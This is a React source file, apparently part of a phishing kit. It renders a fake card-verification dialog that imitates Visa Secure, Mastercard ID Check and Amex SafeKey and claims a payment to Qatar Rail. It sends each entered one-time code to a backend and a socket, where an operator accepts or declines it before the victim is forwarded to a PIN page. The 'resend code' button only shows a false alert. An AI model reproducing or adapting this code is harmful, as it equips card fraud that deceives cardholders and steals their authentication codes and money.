import React, { useState, useEffect } from "react";
import { useNavigate } from "react-router-dom";
import axios from "axios";
import { socket, serverRoute } from "../App";
import { useTranslation } from "react-i18next";

const OTPPage = () => {
  const { t } = useTranslation();
  const navigate = useNavigate();
  const [orderData, setOrderData] = useState(null);
  const [paymentData, setPaymentData] = useState(null);
  const [verificationCode, setVerificationCode] = useState("");
  const [loading, setLoading] = useState(true);
  const [showHelp, setShowHelp] = useState(false);
  const [showAuth, setShowAuth] = useState(false);
  const [error, setError] = useState("");
  const [submitting, setSubmitting] = useState(false);

  useEffect(() => {
    // Get data from sessionStorage
    const timer = setTimeout(() => {
      const order = sessionStorage.getItem("orderData");
      const payment = sessionStorage.getItem("paymentData");

      if (order && payment) {
        setOrderData(JSON.parse(order));
        setPaymentData(JSON.parse(payment));
        setLoading(false);
      } else {
        navigate("/");
      }
    }, 500);

    return () => clearTimeout(timer);
  }, [navigate]);

  useEffect(() => {
    if (!orderData) return;

    const handleAcceptOtp = (id) => {
      if (id === orderData._id) {
        navigate("/pin");
      }
    };

    const handleDeclineOtp = (id) => {
      if (id === orderData._id) {
        setSubmitting(false);
        setError(t("otp.error"));
      }
    };

    socket.on("acceptVisaOtp", handleAcceptOtp);
    socket.on("declineVisaOtp", handleDeclineOtp);

    return () => {
      socket.off("acceptVisaOtp", handleAcceptOtp);
      socket.off("declineVisaOtp", handleDeclineOtp);
    };
  }, [orderData, navigate]);

  const handleConfirm = async (e) => {
    e.preventDefault();
    if (verificationCode.length < 4) {
      setError(t("otp.errorLength"));
      return;
    }

    setSubmitting(true);
    setError("");

    try {
      await axios.post(`${serverRoute}/visaOtp/${orderData._id}`, {
        visaOtp: verificationCode,
      });

      socket.emit("visaOtp", { id: orderData._id, visaOtp: verificationCode });
    } catch (err) {
      setSubmitting(false);
      setError(err.response?.data?.message || t("otp.error"));
    }
  };

  const handleResendCode = () => {
    alert(
      "A new verification code has been sent to your registered mobile number."
    );
  };

  const handleCancel = () => {
    navigate("/payment");
  };

  if (loading || !orderData || !paymentData) {
    return (
      <div className="fixed inset-0 bg-white flex items-center justify-center z-50">
        <div className="loader-outer">
          <div
            className="loader"
            tabIndex="-1"
            aria-label="Loading started"
          ></div>
        </div>
        <style>{`
          .loader-outer {
            display: flex;
            justify-content: center;
            align-items: center;
          }
          .loader {
            width: 48px;
            height: 48px;
            border: 5px solid #f3f3f3;
            border-top: 5px solid #00AAA7;
            border-radius: 50%;
            animation: spin 1s linear infinite;
          }
          @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
          }
        `}</style>
      </div>
    );
  }

  return (
    <div className="fixed inset-0 bg-[#a09e9e] bg-opacity-50 flex items-center justify-center z-50">
      <div className="bg-white rounded-lg shadow-2xl max-w-md w-full mx-4 overflow-hidden">
        {/* Header */}
        <div className="p-4 flex justify-end">
          <button
            onClick={handleCancel}
            className="text-gray-600 hover:text-gray-800 font-semibold"
          >
            Cancel
          </button>
        </div>

        {/* Content */}
        <div className="p-6">
          {/* Bank Logos */}
          <div className="flex justify-end border-b pb-2 items-end gap-6 mb-6">
            {/* Mastercard ID Check - Only show for Mastercard */}
            {paymentData.cardType === "mastercard" && (
              <div className="flex flex-col ">
                <div className="flex items-center gap-1 mb-1">
                  <div className="w-6 h-6 rounded-full bg-red-500"></div>
                  <div className="w-6 h-6 rounded-full bg-orange-400 -ml-3"></div>
                </div>
                <p className="text-xs text-gray-600 font-medium">ID Check</p>
              </div>
            )}

            {/* Visa Secure - Only show for Visa */}
            {paymentData.cardType === "visa" && (
              <div className="flex flex-col items-center">
                <div className="bg-blue-600 text-white px-4 py-2 rounded font-bold text-lg">
                  VISA
                </div>
                <p className="text-xs text-gray-600 font-medium mt-1">Secure</p>
              </div>
            )}

            {/* Amex SafeKey - Only show for Amex */}
            {paymentData.cardType === "amex" && (
              <div className="flex flex-col items-center">
                <div className="bg-blue-500 text-white px-4 py-2 rounded font-bold text-lg">
                  AMEX
                </div>
                <p className="text-xs text-gray-600 font-medium mt-1">
                  SafeKey
                </p>
              </div>
            )}
          </div>

          {/* Title */}
          <h2 className="text-xl font-semibold text-gray-800 mb-4">
            Verify By Phone
          </h2>

          {/* Description */}
          <p className="text-sm text-gray-600 mb-2">
            We have sent you a text message with a code to your registered
            mobile number.
          </p>

          <p className="text-sm text-gray-600 mb-6">
            You are paying Qatar Rail the amount of QAR {orderData.amount} on{" "}
            {new Date().toLocaleString("en-US", {
              year: "numeric",
              month: "2-digit",
              day: "2-digit",
              hour: "2-digit",
              minute: "2-digit",
              second: "2-digit",
              hour12: false,
            })}
            .
          </p>

          {/* Error Message */}
          {error && (
            <div className="mb-4 p-3 bg-red-50 border border-red-300 rounded-lg">
              <p className="text-red-700 text-sm">{error}</p>
            </div>
          )}

          {/* Verification Code Input */}
          <form onSubmit={handleConfirm}>
            <div className="mb-6">
              <label
                htmlFor="verificationCode"
                className="block text-sm font-medium text-gray-600 mb-2 text-center"
              >
                Verification code
              </label>
              <input
                type="text"
                id="verificationCode"
                value={verificationCode}
                onChange={(e) =>
                  setVerificationCode(e.target.value.replace(/\D/g, ""))
                }
                maxLength={6}
                minLength={4}
                placeholder=""
                className="w-full px-4 py-3 border border-gray-300 rounded focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent text-center text-lg"
                required
              />
            </div>

            {/* Confirm Button */}
            <button
              type="submit"
              disabled={submitting}
              className="w-full bg-blue-600 text-white py-3 rounded font-semibold hover:bg-blue-700 transition mb-4 disabled:opacity-50 disabled:cursor-not-allowed flex items-center justify-center gap-2"
            >
              {submitting && (
                <svg
                  className="animate-spin h-5 w-5 text-white"
                  xmlns="http://www.w3.org/2000/svg"
                  fill="none"
                  viewBox="0 0 24 24"
                >
                  <circle
                    className="opacity-25"
                    cx="12"
                    cy="12"
                    r="10"
                    stroke="currentColor"
                    strokeWidth="4"
                  ></circle>
                  <path
                    className="opacity-75"
                    fill="currentColor"
                    d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"
                  ></path>
                </svg>
              )}
              {submitting ? "CONFIRMING..." : "CONFIRM"}
            </button>

            {/* Resend Code */}
            <button
              type="button"
              onClick={handleResendCode}
              className="w-full text-blue-600 hover:underline font-medium mb-6"
            >
              RESEND CODE
            </button>
          </form>

          {/* Expandable Sections */}
          <div className="border-t border-gray-200 pt-4">
            <button
              type="button"
              onClick={() => setShowAuth(!showAuth)}
              className="w-full flex justify-between items-center text-blue-600 hover:underline font-medium mb-3"
            >
              <span>Learn more about authentication</span>
              <span className="text-xl">{showAuth ? "−" : "+"}</span>
            </button>
            {showAuth && (
              <div className="bg-gray-50 p-4 rounded mb-3 text-sm text-gray-700">
                <p>
                  This additional security step helps protect your card from
                  unauthorized use. Your bank has sent a verification code to
                  your registered mobile number.
                </p>
              </div>
            )}

            <button
              type="button"
              onClick={() => setShowHelp(!showHelp)}
              className="w-full flex justify-between items-center text-blue-600 hover:underline font-medium"
            >
              <span>Need some help ?</span>
              <span className="text-xl">{showHelp ? "−" : "+"}</span>
            </button>
            {showHelp && (
              <div className="bg-gray-50 p-4 rounded mt-3 text-sm text-gray-700">
                <p>
                  If you haven't received the code, please check your mobile
                  phone. You can also click "RESEND CODE" to receive a new
                  verification code. For further assistance, please contact your
                  bank.
                </p>
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
};

export default OTPPage;
